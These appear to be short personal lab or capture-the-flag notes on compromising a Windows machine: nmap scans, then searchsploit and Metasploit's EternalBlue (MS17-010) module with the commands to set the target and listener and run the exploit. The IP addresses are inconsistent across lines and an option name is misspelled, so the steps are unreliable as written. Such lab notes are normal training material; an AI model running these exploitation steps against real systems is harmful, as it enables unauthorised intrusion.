Target IP Address: 10.49.129.51

#1 Reconnissance 
-> whoami
root

questions for recon
1. what is this machine
2. whats running on it
3. where are the doors 

#1.1 Scanning
using nmap
-> nmap 10.10.158.28

-> nmap -sV 10.49.158.28

-> nmap -sC -sV 10.49.158.28 (-sC runs nmaps autmated scripts)

#2 Exploitation

-> searchsploit smb windows 10.49.158.28 
(MS17-010 AKA Eternal blue)

 -> msfconsole
 -> search eternalblue
 -> use 0

 -> set RHOSTS <target-ip>
 -> set LHOSTS <current-ip>
 -> check (shows if target is vulnerable)
 -> exploit